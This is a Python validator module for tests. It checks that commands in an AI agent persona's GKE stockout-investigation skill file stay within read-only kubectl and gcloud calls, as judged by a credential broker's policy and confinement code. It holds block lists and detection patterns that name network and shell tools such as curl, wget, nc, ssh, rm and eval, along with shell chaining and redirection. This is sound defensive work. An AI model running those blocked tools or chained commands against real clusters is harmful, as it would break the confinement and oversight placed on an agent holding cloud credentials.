"""Checks every fenced and inline command in the cluster persona's stockout skill
against the credential broker's real Python evaluators.

    python3 -m unittest tests/test_stockout_persona_skill_commands.py

Evaluates every parsed argv directly against:
- credential_proxy.session_kubectl_flag_refusal (profile role)
- command_policy.evaluate
- task_confinement.confine (regional and zonal ClusterTarget)

Also rejects shell chaining (;, &&, ||, $(...), backticks, unquoted #, redirections),
shell grouping (unquoted parentheses/braces), backslash line continuations and trailing
backslashes, pipe stages other than jq (and file-reading jq flags / unexpanded variables),
4-space indented code blocks, raw HTML code blocks/CLI tags, CLI commands anywhere inside
markdown/yaml/json/text fences, disallowed binaries, inline command snippets (including
paths, leading redirections, env assignments, wrappers, and adjacent punctuation runs like
`)&&`/`((`/`{(`/`}&&`), positional region hardcoding on `regions describe`, unscoped ConfigMap
lists, and any cluster-autoscaler-status output flag (including `kind/name` and clustered short
`-o` flags) other than exact `-o jsonpath={.data.status}`.
"""

from __future__ import annotations

import pathlib
import re
import shlex
import sys
import unittest

from markdown_it import MarkdownIt

_REPO_ROOT = pathlib.Path(__file__).resolve().parents[1]
_SCRIPTS_DIR = _REPO_ROOT / "agents" / "platform" / "scripts"
if str(_SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(_SCRIPTS_DIR))

import command_policy  # noqa: E402
import credential_proxy  # noqa: E402
import task_confinement  # noqa: E402

_SKILL_PATH = (
    _REPO_ROOT / "agents" / "cluster" / "persona" / "skills" / "gke-stockout-investigator" / "SKILL.md"
)

_ALLOWED_KUBECTL_VERBS = frozenset({"get", "describe", "top", "version"})
_ALLOWED_PIPE_TAILS = frozenset({"jq"})
_ALLOWED_JQ_FLAGS = frozenset({"-r", "-c", "-e", "-n", "-s", "-S"})
_ALLOWED_GCLOUD_PATHS = frozenset({
    ("container", "clusters", "describe"),
    ("container", "node-pools", "list"),
    ("compute", "regions", "describe"),
    ("alpha", "services", "quota", "list"),
    ("compute", "reservations", "list"),
    ("beta", "compute", "advice", "capacity"),
    ("beta", "compute", "advice", "capacity-history"),
})
_NON_SHELL_FENCE_LANGS = frozenset({"markdown", "md", "yaml", "yml", "json", "text", "txt"})
_WRAPPER_COMMANDS = frozenset({
    "env", "sudo", "doas", "command", "watch", "time", "nice", "ionice", "strace",
    "busybox", "timeout", "nohup", "setsid", "stdbuf", "xargs", "exec", "eval",
})
_CLI_BINARIES = frozenset({
    "kubectl", "gcloud", "python", "python3", "git", "gh", "helm", "bash", "sh", "zsh", "curl", "wget",
    "rm", "crane", "docker", "podman", "kustomize", "terraform", "gsutil", "bq", "crictl",
})
_COMMAND_OPENERS = _CLI_BINARIES | _WRAPPER_COMMANDS | frozenset({
    "jq", "node", "cd", "source", "chmod", "chown", "mv", "cp", "tee", "nc",
    "ssh", "scp", "cat", "echo", "printf", "ruby", "perl", "awk", "sed", "pkill",
})
_NON_SHELL_WRAPPER_BINARIES = frozenset({"sudo", "doas", "busybox"})
_ENV_ASSIGN_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*\+?=")
_REDIR_OPERATORS = ("<<<", "<<-", "<<", ">>", "<>", ">&", ">|", "<&", "<", ">")
_REDIR_OP_ONLY_RE = re.compile(r"^(?:\d+)?(?:<<<|<<-?|>>|<>|>[&|]|<&|[<>])$")
_SHELL_PUNCTUATION_CHARS = ";&|(){}"
_LEADING_SHELL_TOKENS = frozenset({"$", "!", "(", "{", "if", "then", "else", "elif", "do", "while", "until", "for"})
_FORBIDDEN_INLINE_SUBSTRINGS = (
    "vcs.py",
    "submit_suggestion",
    "gitops_preflight",
    "get-credentials",
    "accelerator-types",
)
_HTML_CODE_RE = re.compile(r"<\s*(?:pre|code|kbd)\b", re.IGNORECASE)
_HTML_CLOSE_TAG_RE = re.compile(r"^\s*</")
# Broad by design: non-shell fences reject `_CLI_BINARIES` and unambiguous
# wrappers (`sudo`/`doas`/`busybox`) before whitespace, quotes, common
# YAML/JSON/shell/HTML delimiters, or end-of-line. `env` matches shell-wrapper
# invocations (flag, `KEY=`, command opener, or bare `-` before one of those or
# `;`/`|`/`&`) and same-line `[...]` array invocations (`["env", ...]`,
# `[env, -]`) so benign `env:` / `"env":` / `{"mode": "env", ...}` / prose
# (`env - the target environment`, `In this env, time matters.`, `env -> cluster`)
# stays accepted.
_ENV_OPENERS_PATTERN = "|".join(sorted(_COMMAND_OPENERS))
_CLI_ANYWHERE_RE = re.compile(
    r"(?<![A-Za-z0-9_.-])(?:"
    + "|".join(sorted(_CLI_BINARIES | _NON_SHELL_WRAPPER_BINARIES))
    + r")(?:[\"']?\s*(?:[,;\]})&|><]|$)|[\"']?\s+)"
    r"|(?<![A-Za-z0-9_.-])env[\"']?\s+(?:(?:[\"']?-[\"']?\s+)?(?:[\"']?-[A-Za-z0-9-]\S*|[\"']?[A-Za-z_][A-Za-z0-9_]*=|[\"']?(?:[A-Za-z0-9_./-]+/)?(?:"
    + _ENV_OPENERS_PATTERN
    + r")\b)|[\"']?-[\"']?\s*[;|&])"
    r"|\[\s*[\"']?(?:[A-Za-z0-9_./-]+/)?env[\"']?\s*,\s*[\"']?(?:-(?:[A-Za-z0-9-]\S*|[\"']?\s*[,\]])|[A-Za-z_][A-Za-z0-9_]*=|(?:[A-Za-z0-9_./-]+/)?(?:"
    + _ENV_OPENERS_PATTERN
    + r")\b)",
    re.IGNORECASE,
)
_CONFIGMAP_RESOURCES = frozenset({"cm", "configmap", "configmaps"})
_PLACEHOLDER_RE = re.compile(r"<[A-Za-z][A-Za-z0-9_-]*>")
_STANDALONE_PLACEHOLDER_RE = re.compile(
    r"(?:(?<![^\s>])|(?<!\S)[A-Za-z_][A-Za-z0-9_]*=)<[A-Za-z][A-Za-z0-9_./:-]*>(?:[-/:@,.]<[A-Za-z][A-Za-z0-9_./:-]*>)*(?!\S)"
)
_ANY_PLACEHOLDER_RE = re.compile(r"<[^<>\s]+>")
_UNEXPANDED_VAR_RE = re.compile(r"\$[A-Za-z0-9_{@*?!#$-]")
_SAMPLE_PROJECT = "demo-proj"
_SAMPLE_CLUSTER = "demo-cluster"
# Non-default region/zone so a hardcoded `us-central1` in SKILL.md fails confinement.
_SAMPLE_REGION = "europe-west4"
_SAMPLE_ZONE = "europe-west4-a"
_REQUIRED_PROJECT_FLAG = '--project "$PROFILE_TASK_PROJECT"'
_CAS_REQUIRED_OUTPUT = ("jsonpath={.data.status}",)
_PLACEHOLDER_VALUES = {
    "<region>": _SAMPLE_REGION,
    "<class>": "demo-class",
    "<namespace>": "demo-ns",
    "<pod>": "demo-pod",
    "<name>": "demo-buf",
    "<rs>": "demo-rs",
    "<FAMILY>": "N4",
    "<machine-types>": "g2-standard-4,g2-standard-12",
    "<machine-type>": "g2-standard-4",
    "<project>": _SAMPLE_PROJECT,
    "<cluster>": _SAMPLE_CLUSTER,
}
_PROSE_FRAGMENTS_ALLOWLIST = frozenset({
    "kubectl get computeclass <class>",
    "kubectl get computeclass",
    "kubectl get pods",
    "kubectl get events",
    "gcloud compute regions describe",
    "gcloud alpha services quota list",
    "kubectl",
    "gcloud",
    "jq",
})


def _split_unquoted_shell_segments(text: str) -> list[str]:
    """Split shell text on any unquoted character in `_SHELL_PUNCTUATION_CHARS`.

    Distinguishes quoted/escaped literal punctuation (e.g. `")&&"`, `";"`, `"|"`)
    from unquoted punctuation runs (`)&&`, `((`, `{(`, `}&&`) that `shlex` with
    `punctuation_chars` otherwise coalesces into one token without preserving
    whether it was quoted.
    """
    pieces: list[str] = []
    buf: list[str] = []
    in_single = False
    in_ansi_single = False
    in_double = False
    prev_unescaped_redir = ""
    i = 0
    n = len(text)
    while i < n:
        ch = text[i]
        nxt = text[i + 1] if i + 1 < n else ""
        if in_single:
            prev_unescaped_redir = ""
            if ch == "'":
                in_single = False
            buf.append(ch)
            i += 1
            continue
        if in_ansi_single:
            prev_unescaped_redir = ""
            if ch == "\\" and nxt:
                buf.append(ch)
                buf.append(nxt)
                i += 2
                continue
            if ch == "'":
                in_ansi_single = False
            buf.append(ch)
            i += 1
            continue
        if in_double:
            prev_unescaped_redir = ""
            if ch == "\\" and nxt:
                buf.append(ch)
                buf.append(nxt)
                i += 2
                continue
            if ch == '"':
                in_double = False
            buf.append(ch)
            i += 1
            continue
        if ch == "\\" and nxt:
            prev_unescaped_redir = ""
            buf.append(ch)
            buf.append(nxt)
            i += 2
            continue
        if ch == "$" and nxt == "'":
            prev_unescaped_redir = ""
            in_ansi_single = True
            buf.append(ch)
            buf.append(nxt)
            i += 2
            continue
        if ch == "'":
            prev_unescaped_redir = ""
            in_single = True
            buf.append(ch)
            i += 1
            continue
        if ch == '"':
            prev_unescaped_redir = ""
            in_double = True
            buf.append(ch)
            i += 1
            continue
        if ch in _SHELL_PUNCTUATION_CHARS:
            # Keep unescaped `>&` / `<&` fd-duplication and `>|` noclobber
            # redirections intact for `_segment_opens_with_binary`, while still
            # splitting `&>` and escaped `\>&`/`\<&`/`\>|`.
            if (ch == "&" and prev_unescaped_redir in ("<", ">")) or (
                ch == "|" and prev_unescaped_redir == ">"
            ):
                prev_unescaped_redir = ""
                buf.append(ch)
                i += 1
                continue
            prev_unescaped_redir = ""
            piece = "".join(buf).strip()
            if piece:
                pieces.append(piece)
            buf = []
            i += 1
            continue
        if ch in ("<", ">"):
            prev_unescaped_redir = ch if prev_unescaped_redir == "" else ""
        else:
            prev_unescaped_redir = ""
        buf.append(ch)
        i += 1
    piece = "".join(buf).strip()
    if piece:
        pieces.append(piece)
    return pieces


def _split_shell_words(raw_piece: str) -> tuple[list[tuple[str, str]], bool]:
    """Split a shell segment into ``(raw_token, unquoted_token)`` pairs and an
    ``unterminated`` flag.

    Matches Bash's ``IO_NUMBER`` + redirection-operator lexing: unquoted
    redirection operators (``<<<``, ``<<-``, ``<<``, ``>>``, ``<>``, ``>&``,
    ``>|``, ``<&``, ``<``, ``>``) are emitted as standalone tokens, folding a
    preceding unquoted all-digit word into the operator (e.g. ``2>``).
    Preserves raw quoting alongside unquoted values (including ANSI-C ``$'...'``
    and Bash locale ``$"..."`` quoting) so attached empty-quoted redirection
    targets (``<<<""``, ``<''``, ``>""``, ``2>>''``) and glued redirections
    (``>/dev/null> /tmp/x``, ``FOO=1>/dev/null``, ``kubectl>/dev/null``)
    tokenize cleanly.
    """
    tokens: list[tuple[str, str]] = []
    raw_buf: list[str] = []
    val_buf: list[str] = []
    has_token = False
    expecting_redir_target = False
    in_single = False
    in_ansi_single = False
    in_double = False
    i = 0
    n = len(raw_piece)
    while i < n:
        ch = raw_piece[i]
        nxt = raw_piece[i + 1] if i + 1 < n else ""
        if in_single:
            if ch == "'":
                in_single = False
                raw_buf.append(ch)
            else:
                raw_buf.append(ch)
                val_buf.append(ch)
            i += 1
            continue
        if in_ansi_single:
            if ch == "\\" and nxt:
                raw_buf.append(ch)
                raw_buf.append(nxt)
                val_buf.append(nxt)
                i += 2
                continue
            if ch == "'":
                in_ansi_single = False
                raw_buf.append(ch)
            else:
                raw_buf.append(ch)
                val_buf.append(ch)
            i += 1
            continue
        if in_double:
            if ch == "\\" and nxt:
                raw_buf.append(ch)
                raw_buf.append(nxt)
                if nxt in ('"', "\\", "$", "`"):
                    val_buf.append(nxt)
                else:
                    val_buf.append(ch)
                    val_buf.append(nxt)
                i += 2
                continue
            if ch == '"':
                in_double = False
                raw_buf.append(ch)
            else:
                raw_buf.append(ch)
                val_buf.append(ch)
            i += 1
            continue
        if ch.isspace():
            if has_token:
                tokens.append(("".join(raw_buf), "".join(val_buf)))
                raw_buf = []
                val_buf = []
                has_token = False
                expecting_redir_target = False
            i += 1
            continue
        if ch in ("<", ">"):
            op = next(o for o in _REDIR_OPERATORS if raw_piece.startswith(o, i))
            if has_token and not expecting_redir_target and all("0" <= c <= "9" for c in raw_buf):
                fd_op = "".join(raw_buf) + op
                tokens.append((fd_op, fd_op))
                raw_buf = []
                val_buf = []
                has_token = False
            else:
                if has_token:
                    tokens.append(("".join(raw_buf), "".join(val_buf)))
                    raw_buf = []
                    val_buf = []
                    has_token = False
                tokens.append((op, op))
            expecting_redir_target = True
            i += len(op)
            continue
        has_token = True
        if ch == "\\" and nxt:
            raw_buf.append(ch)
            raw_buf.append(nxt)
            val_buf.append(nxt)
            i += 2
            continue
        if ch == "$" and nxt == "'":
            in_ansi_single = True
            raw_buf.append(ch)
            raw_buf.append(nxt)
            i += 2
            continue
        if ch == "$" and nxt == '"':
            in_double = True
            raw_buf.append(ch)
            raw_buf.append(nxt)
            i += 2
            continue
        if ch == "'":
            in_single = True
            raw_buf.append(ch)
            i += 1
            continue
        if ch == '"':
            in_double = True
            raw_buf.append(ch)
            i += 1
            continue
        raw_buf.append(ch)
        val_buf.append(ch)
        i += 1
    if has_token:
        tokens.append(("".join(raw_buf), "".join(val_buf)))
    return tokens, (in_single or in_ansi_single or in_double)


def _tokenize_shell_segments(text: str) -> list[list[tuple[str, str]]]:
    """Split shell text into top-level command segments of ``(raw, unquoted)`` token pairs."""
    segments: list[list[tuple[str, str]]] = []
    for raw_piece in _split_unquoted_shell_segments(text):
        tokens, unterminated = _split_shell_words(raw_piece)
        if tokens:
            segments.append(tokens)
        if unterminated:
            for fallback_piece in re.split(r"[;&|(){}]+", raw_piece):
                fb_tokens, _ = _split_shell_words(fallback_piece)
                if fb_tokens:
                    segments.append(fb_tokens)
    return segments


def _segment_opens_with_binary(seg: list[tuple[str, str]]) -> bool:
    """Return True if a tokenized shell segment opens with a binary in `_COMMAND_OPENERS`."""
    i = 0
    while i < len(seg):
        raw_tok, _ = seg[i]
        if raw_tok in _LEADING_SHELL_TOKENS or _ENV_ASSIGN_RE.match(raw_tok):
            i += 1
            continue
        if _REDIR_OP_ONLY_RE.match(raw_tok):
            i += 2
            continue
        break
    if i >= len(seg):
        return False
    _, first_val = seg[i]
    first = first_val.lstrip("(!{$").strip("\"'")
    base = pathlib.PurePosixPath(first).name if first else ""
    return base in _COMMAND_OPENERS


def _inline_looks_like_command(span: str) -> bool:
    """Return True if any command segment in span opens with a known CLI binary."""
    # `<name>` or `<owner/repo>` is a doc placeholder (e.g. `<pod> on node`,
    # `KUBECONFIG=<path/to/config>`), whereas `<in>out`, `<in>&1`, `</dev/null> /tmp/x`,
    # `<<<hi> /tmp/x`, `kubectl<in> /tmp/x`, and `2<in> /tmp/x` are shell redirections:
    # check with all `<[^<>\s]+>` placeholders neutralized first, then with only
    # standalone whitespace-delimited placeholders neutralized.
    for pattern in (_ANY_PLACEHOLDER_RE, _STANDALONE_PLACEHOLDER_RE):
        for seg in _tokenize_shell_segments(pattern.sub("placeholder", span)):
            if _segment_opens_with_binary(seg):
                return True
    return False


def _extract_shell_lines(markdown_text: str) -> tuple[list[tuple[str, str]], list[str]]:
    """Return ((origin, command_line) list, non_shell_fence_errors)."""
    tokens = MarkdownIt("commonmark").parse(markdown_text)
    commands: list[tuple[str, str]] = []
    errors: list[str] = []

    for tok in tokens:
        line_no = (tok.map[0] + 1) if tok.map else 0
        if tok.type == "code_block":
            errors.append(
                f"indented code block line {line_no}: use a plain ```bash fence instead of an indented code block"
            )
            continue
        if tok.type == "html_block":
            if _HTML_CODE_RE.search(tok.content) or _CLI_ANYWHERE_RE.search(tok.content):
                errors.append(f"html block line {line_no}: raw HTML code/CLI block is forbidden")
            continue
        if tok.type == "fence":
            info = tok.info.strip().lower()
            lang = info.split()[0] if info else ""
            if lang in _NON_SHELL_FENCE_LANGS:
                for offset, raw in enumerate(tok.content.splitlines(), start=1):
                    if _CLI_ANYWHERE_RE.search(raw):
                        errors.append(
                            f"fence({lang}) line {line_no + offset}: CLI command inside non-shell fence: {raw.strip()!r}"
                        )
                continue
            # Any other fence (sh, BASH, bash title=..., empty, ~~~, ````bash, etc.) is checked
            # and rejected unless it is an exact ```bash fence (so shipped_persona_commands_test.go
            # always inspects it too).
            if tok.markup != "```" or tok.info.strip() != "bash":
                errors.append(
                    f"fence({tok.markup}{tok.info.strip()}) line {line_no}: use a plain ```bash fence for commands"
                )
            # Forbid backslash line continuations and trailing backslashes so
            # every command sits on one line (matching shipped_persona_commands_test.go's
            # bashBlockLines without trailing-space or blank/comment continuation quirks).
            for offset, raw in enumerate(tok.content.splitlines(), start=1):
                stripped = raw.strip()
                if not stripped or stripped.startswith("#"):
                    continue
                if stripped.endswith("\\"):
                    errors.append(
                        f"fence line {line_no + offset}: backslash line continuations and trailing backslashes are forbidden: {stripped!r}"
                    )
                    continue
                commands.append((f"fence line {line_no + offset}", stripped))
        elif tok.type == "inline" and tok.children:
            html_depth = 0
            for child in tok.children:
                if child.type == "html_inline":
                    if _HTML_CODE_RE.search(child.content) or _CLI_ANYWHERE_RE.search(child.content):
                        errors.append(f"inline html line {line_no}: raw HTML code/CLI tag is forbidden: {child.content!r}")
                    stripped_tag = child.content.strip()
                    if _HTML_CLOSE_TAG_RE.match(stripped_tag):
                        html_depth = max(0, html_depth - 1)
                    elif not stripped_tag.endswith("/>") and not stripped_tag.startswith("<!--"):
                        html_depth += 1
                    continue
                if child.type == "text" and html_depth > 0:
                    if _CLI_ANYWHERE_RE.search(child.content):
                        errors.append(
                            f"inline html line {line_no}: CLI command inside inline HTML is forbidden: {child.content!r}"
                        )
                    continue
                if child.type != "code_inline":
                    continue
                span = child.content.strip()
                if not span:
                    continue
                lower = span.lower()
                if "$(" in span or "`" in span:
                    errors.append(f"inline line {line_no}: command substitution is forbidden in `{span}`")
                    continue
                for bad in _FORBIDDEN_INLINE_SUBSTRINGS:
                    if bad in lower:
                        errors.append(f"inline line {line_no}: forbidden command token {bad!r} in `{span}`")
                if "cluster-autoscaler-status" in lower and (
                    "-o" in lower or "--output" in lower or "yaml" in lower or "json" in lower
                ):
                    if lower != "cluster-autoscaler-status":
                        errors.append(
                            f"inline line {line_no}: cluster-autoscaler-status must only be read via the fenced jsonpath block: `{span}`"
                        )
                if _inline_looks_like_command(span):
                    if span in _PROSE_FRAGMENTS_ALLOWLIST:
                        continue
                    commands.append((f"inline line {line_no}", span))
    return commands, errors


def _split_top_level_pipes(line: str) -> tuple[list[str], str | None]:
    """Split line on unquoted single `|`, rejecting other shell metacharacters."""
    segments: list[str] = []
    buf: list[str] = []
    in_single = False
    in_double = False
    i = 0
    n = len(line)
    while i < n:
        ch = line[i]
        nxt = line[i + 1] if i + 1 < n else ""
        if in_single:
            if ch == "'":
                in_single = False
            buf.append(ch)
            i += 1
            continue
        if in_double:
            if ch == "\\" and nxt:
                buf.append(ch)
                buf.append(nxt)
                i += 2
                continue
            if ch == '"':
                in_double = False
                buf.append(ch)
                i += 1
                continue
            if ch == "`" or (ch == "$" and nxt == "("):
                return [], "command substitution inside double quotes is forbidden"
            buf.append(ch)
            i += 1
            continue
        # Outside quotes.
        if ch == "\\":
            if not nxt:
                return [], "trailing backslash outside quotes is forbidden"
            buf.append(ch)
            buf.append(nxt)
            i += 2
            continue
        if ch == "'":
            in_single = True
            buf.append(ch)
            i += 1
        elif ch == '"':
            in_double = True
            buf.append(ch)
            i += 1
        elif ch == "#":
            return [], "inline shell comment `#` is forbidden"
        elif ch == ";":
            return [], "command separator `;` is forbidden"
        elif ch == "&":
            return [], "operator `&` / `&&` is forbidden"
        elif ch in "(){}":
            return [], f"shell grouping `{ch}` is forbidden"
        elif ch == "`":
            return [], "backtick command substitution is forbidden"
        elif ch == "$" and nxt == "(":
            return [], "`$(...)` command substitution is forbidden"
        elif ch == "$" and nxt in ("'", '"'):
            return [], "ANSI-C/locale quoting `$'...'` / `$\"...\"` is forbidden"
        elif ch == "|":
            if nxt == "|":
                return [], "operator `||` is forbidden"
            segments.append("".join(buf).strip())
            buf = []
            i += 1
        elif ch in (">", "<"):
            # Allow <placeholder> tokens; reject bare redirections.
            if ch == "<":
                m = _PLACEHOLDER_RE.match(line, i)
                if m:
                    buf.append(m.group(0))
                    i = m.end()
                    continue
            return [], f"shell redirection `{ch}` is forbidden"
        else:
            buf.append(ch)
            i += 1
    if in_single or in_double:
        return [], "unterminated quote"
    segments.append("".join(buf).strip())
    if any(not seg for seg in segments):
        return [], "empty pipeline segment"
    return segments, None


def _strip_single_quoted_outside_double(text: str) -> str:
    """Remove POSIX single-quoted spans only when outside double quotes."""
    out: list[str] = []
    in_single = False
    in_double = False
    i = 0
    n = len(text)
    while i < n:
        ch = text[i]
        nxt = text[i + 1] if i + 1 < n else ""
        if in_single:
            if ch == "'":
                in_single = False
            i += 1
            continue
        if in_double:
            if ch == "\\" and nxt:
                out.append(ch)
                out.append(nxt)
                i += 2
                continue
            if ch == '"':
                in_double = False
            out.append(ch)
            i += 1
            continue
        if ch == "\\" and nxt:
            out.append(ch)
            out.append(nxt)
            i += 2
            continue
        if ch == "'":
            in_single = True
            i += 1
            continue
        if ch == '"':
            in_double = True
        out.append(ch)
        i += 1
    return "".join(out)


def _substitute(
    stage: str,
    location: str,
    *,
    placeholder_values: dict[str, str] | None = None,
    location_placeholders: tuple[str, ...] = (),
) -> tuple[str, str | None]:
    # Preserve double-quote parity when substituting `"$PROFILE_TASK_*"` so an
    # escaped quote (`\"`) cannot flip quote state before checking variables.
    out = (
        stage.replace('"$PROFILE_TASK_PROJECT"', f'"{_SAMPLE_PROJECT}"')
        .replace('"$PROFILE_TASK_LOCATION"', f'"{location}"')
        .replace('"$PROFILE_TASK_CLUSTER"', f'"{_SAMPLE_CLUSTER}"')
    )
    for loc_placeholder in location_placeholders:
        out = out.replace(loc_placeholder, location)
    placeholders = _PLACEHOLDER_VALUES if placeholder_values is None else placeholder_values
    for placeholder, value in placeholders.items():
        out = out.replace(placeholder, value)
    leftover = _PLACEHOLDER_RE.search(out)
    if leftover:
        return "", f"unknown placeholder {leftover.group(0)}"
    # Ignore jsonpath / jq '$' inside POSIX single quotes outside double quotes.
    unquoted = _strip_single_quoted_outside_double(out)
    var = _UNEXPANDED_VAR_RE.search(unquoted)
    if var:
        return "", f"unexpanded variable near {var.group(0)!r}"
    return out, None


def _is_kubectl_configmap_list(words: list[str], rest: list[str] | None) -> bool:
    """Return True if kubectl get/describe lists all ConfigMaps without a specific name."""
    positionals = words + (rest or [])
    if len(positionals) != 2 or positionals[0] not in ("get", "describe"):
        return False
    kinds = {part.lower().split(".", 1)[0] for part in positionals[1].split(",")}
    return bool(kinds & _CONFIGMAP_RESOURCES)


def _flag_values(flags: list[tuple[str, str | None]], flag_name: str) -> list[str]:
    return [val for name, val in flags if name == flag_name and val is not None]


def validate_markdown(
    markdown_text: str,
    *,
    require_all_gcloud_paths: bool = False,
    allowed_gcloud_paths: frozenset[tuple[str, ...]] = _ALLOWED_GCLOUD_PATHS,
    allowed_project_values: frozenset[str] = frozenset({"$PROFILE_TASK_PROJECT"}),
    allowed_cluster_values: frozenset[str] = frozenset({"$PROFILE_TASK_CLUSTER"}),
    placeholder_values: dict[str, str] | None = None,
    location_placeholders: tuple[str, ...] = (),
) -> list[str]:
    """Validate every fenced and inline command in markdown_text. Returns error strings."""
    commands, errors = _extract_shell_lines(markdown_text)
    t_reg = task_confinement.ClusterTarget(
        project=_SAMPLE_PROJECT, location=_SAMPLE_REGION, cluster=_SAMPLE_CLUSTER
    )
    t_zon = task_confinement.ClusterTarget(
        project=_SAMPLE_PROJECT, location=_SAMPLE_ZONE, cluster=_SAMPLE_CLUSTER
    )
    kubectl_count = 0
    gcloud_count = 0
    seen_gcloud_paths: set[tuple[str, ...]] = set()

    for origin, line in commands:
        stages, split_err = _split_top_level_pipes(line)
        if split_err:
            errors.append(f"{origin}: {split_err}: {line!r}")
            continue
        if len(stages) > 1:
            for tail in stages[1:]:
                tail_var = _UNEXPANDED_VAR_RE.search(_strip_single_quoted_outside_double(tail))
                if tail_var:
                    errors.append(
                        f"{origin}: unexpanded variable in pipe stage near {tail_var.group(0)!r}: {line!r}"
                    )
                    continue
                try:
                    tail_tokens = shlex.split(tail, posix=True)
                except ValueError as exc:
                    errors.append(f"{origin}: unparseable pipe stage ({exc}): {line!r}")
                    continue
                if not tail_tokens:
                    continue
                tail_first = tail_tokens[0]
                if tail_first not in _ALLOWED_PIPE_TAILS:
                    errors.append(f"{origin}: pipe stage {tail_first!r} is forbidden (only jq): {line!r}")
                    continue
                jq_positionals = 0
                for arg in tail_tokens[1:]:
                    if arg.startswith("-"):
                        if arg not in _ALLOWED_JQ_FLAGS:
                            errors.append(
                                f"{origin}: jq flag {arg!r} is forbidden (only {sorted(_ALLOWED_JQ_FLAGS)}): {line!r}"
                            )
                    else:
                        jq_positionals += 1
                if jq_positionals > 1:
                    errors.append(
                        f"{origin}: jq must take only a filter expression (no input file args): {line!r}"
                    )
        head = stages[0]
        try:
            raw_tokens = shlex.split(head, posix=True)
        except ValueError as exc:
            errors.append(f"{origin}: unparseable shell line ({exc}): {line!r}")
            continue
        if not raw_tokens:
            continue
        binary = raw_tokens[0]
        if binary not in ("kubectl", "gcloud"):
            errors.append(f"{origin}: binary {binary!r} is forbidden (only kubectl/gcloud): {line!r}")
            continue

        sub_reg, sub_err = _substitute(
            head,
            _SAMPLE_REGION,
            placeholder_values=placeholder_values,
            location_placeholders=location_placeholders,
        )
        if sub_err:
            errors.append(f"{origin}: {sub_err}: {line!r}")
            continue
        sub_zon, _ = _substitute(
            head,
            _SAMPLE_ZONE,
            placeholder_values=placeholder_values,
            location_placeholders=location_placeholders,
        )
        argv_reg = shlex.split(sub_reg, posix=True)
        argv_zon = shlex.split(sub_zon, posix=True)

        pol_failed = False
        for label, argv in (("regional", argv_reg), ("zonal", argv_zon)):
            pol = command_policy.evaluate(argv)
            if not pol.allowed:
                errors.append(f"{origin}: command_policy ({label}) refused ({pol!r}): {line!r}")
                pol_failed = True
        if pol_failed:
            continue

        if binary == "kubectl":
            kubectl_count += 1
            for label, argv in (("regional", argv_reg), ("zonal", argv_zon)):
                flag_refusal = credential_proxy.session_kubectl_flag_refusal(
                    credential_proxy.CALLER_ROLE_PROFILE, argv
                )
                if flag_refusal is not None:
                    errors.append(
                        f"{origin}: session_kubectl_flag_refusal ({label}) rejected {flag_refusal!r}: {line!r}"
                    )
            try:
                kflags, kwords, krest = task_confinement._kubectl_walk(argv_reg)
            except task_confinement.ConfinementRefusal as exc:
                errors.append(f"{origin}: task_confinement._kubectl_walk refused ({exc}): {line!r}")
                continue
            if not kwords or kwords[0] not in _ALLOWED_KUBECTL_VERBS:
                errors.append(
                    f"{origin}: kubectl verb not in {_ALLOWED_KUBECTL_VERBS} (got {kwords[:1]!r}): {line!r}"
                )
            if any("cluster-autoscaler-status" in tok.lower() for tok in argv_reg):
                outs = tuple(_flag_values(kflags, "--output"))
                if outs != _CAS_REQUIRED_OUTPUT:
                    errors.append(
                        f"{origin}: cluster-autoscaler-status must pass exact -o jsonpath='{{.data.status}}', got {outs!r}"
                    )
            if _is_kubectl_configmap_list(kwords, krest):
                errors.append(
                    f"{origin}: unscoped ConfigMap list is forbidden (would dump cluster-autoscaler-status): {line!r}"
                )
            for label, argv, target in (("regional", argv_reg, t_reg), ("zonal", argv_zon, t_zon)):
                try:
                    task_confinement.confine(argv, None, target)
                except task_confinement.ConfinementRefusal as exc:
                    errors.append(f"{origin}: task_confinement ({label}) refused ({exc}): {line!r}")
        else:
            gcloud_count += 1
            try:
                raw_flags, raw_words = task_confinement._gcloud_walk(raw_tokens)
                _, gwords = task_confinement._gcloud_walk(argv_reg)
            except task_confinement.ConfinementRefusal as exc:
                errors.append(f"{origin}: task_confinement._gcloud_walk refused ({exc}): {line!r}")
                continue
            proj_vals = _flag_values(raw_flags, "--project")
            if len(proj_vals) != 1 or proj_vals[0] not in allowed_project_values:
                if allowed_project_values == frozenset({"$PROFILE_TASK_PROJECT"}):
                    errors.append(f"{origin}: gcloud call missing {_REQUIRED_PROJECT_FLAG}: {line!r}")
                else:
                    errors.append(
                        f"{origin}: gcloud call must pass --project in {sorted(allowed_project_values)}: {line!r}"
                    )
            confined = task_confinement._gcloud_confined_command(gwords)
            if confined is None:
                errors.append(
                    f"{origin}: gcloud command {tuple(gwords)!r} is missing from GCLOUD_CONFINED_COMMANDS: {line!r}"
                )
                path: tuple[str, ...] = ()
            else:
                path, _ = confined
                if path not in allowed_gcloud_paths:
                    errors.append(f"{origin}: gcloud path {path!r} is not in allowed reads: {line!r}")
                else:
                    seen_gcloud_paths.add(path)
            if path == ("compute", "regions", "describe") and raw_words != ["compute", "regions", "describe", "<region>"]:
                errors.append(f"{origin}: regions describe must use <region> as its sole positional argument, not a hardcoded region: {line!r}")
            if path == ("container", "clusters", "describe"):
                if (
                    len(raw_words) != 4
                    or raw_words[:3] != ["container", "clusters", "describe"]
                    or raw_words[3] not in allowed_cluster_values
                ):
                    errors.append(
                        f"{origin}: clusters describe must use one of {sorted(allowed_cluster_values)} "
                        f"as its sole positional argument, got {raw_words!r}: {line!r}"
                    )
            if path == ("container", "node-pools", "list"):
                clusters = _flag_values(raw_flags, "--cluster")
                if len(clusters) != 1 or clusters[0] not in allowed_cluster_values:
                    errors.append(
                        f"{origin}: node-pools list must pass --cluster in {sorted(allowed_cluster_values)}, "
                        f"got {clusters!r}: {line!r}"
                    )
            if path in {("beta", "compute", "advice", "capacity"), ("beta", "compute", "advice", "capacity-history")}:
                regions = _flag_values(raw_flags, "--region")
                if regions != ["<region>"]:
                    errors.append(
                        f"{origin}: capacity advice must pass --region=<region> placeholder, got {regions!r}: {line!r}"
                    )
            if path == ("alpha", "services", "quota", "list"):
                filters = _flag_values(raw_flags, "--filter")
                if (
                    len(filters) != 1
                    or "dimensions.region=<region>" not in filters[0]
                    or "dimensions.vm_family=<FAMILY>" not in filters[0]
                    or re.search(r"\bOR\b", filters[0], re.IGNORECASE)
                ):
                    errors.append(
                        f"{origin}: alpha services quota list must pass one --filter with "
                        f"dimensions.region=<region> AND dimensions.vm_family=<FAMILY> (no OR): {line!r}"
                    )
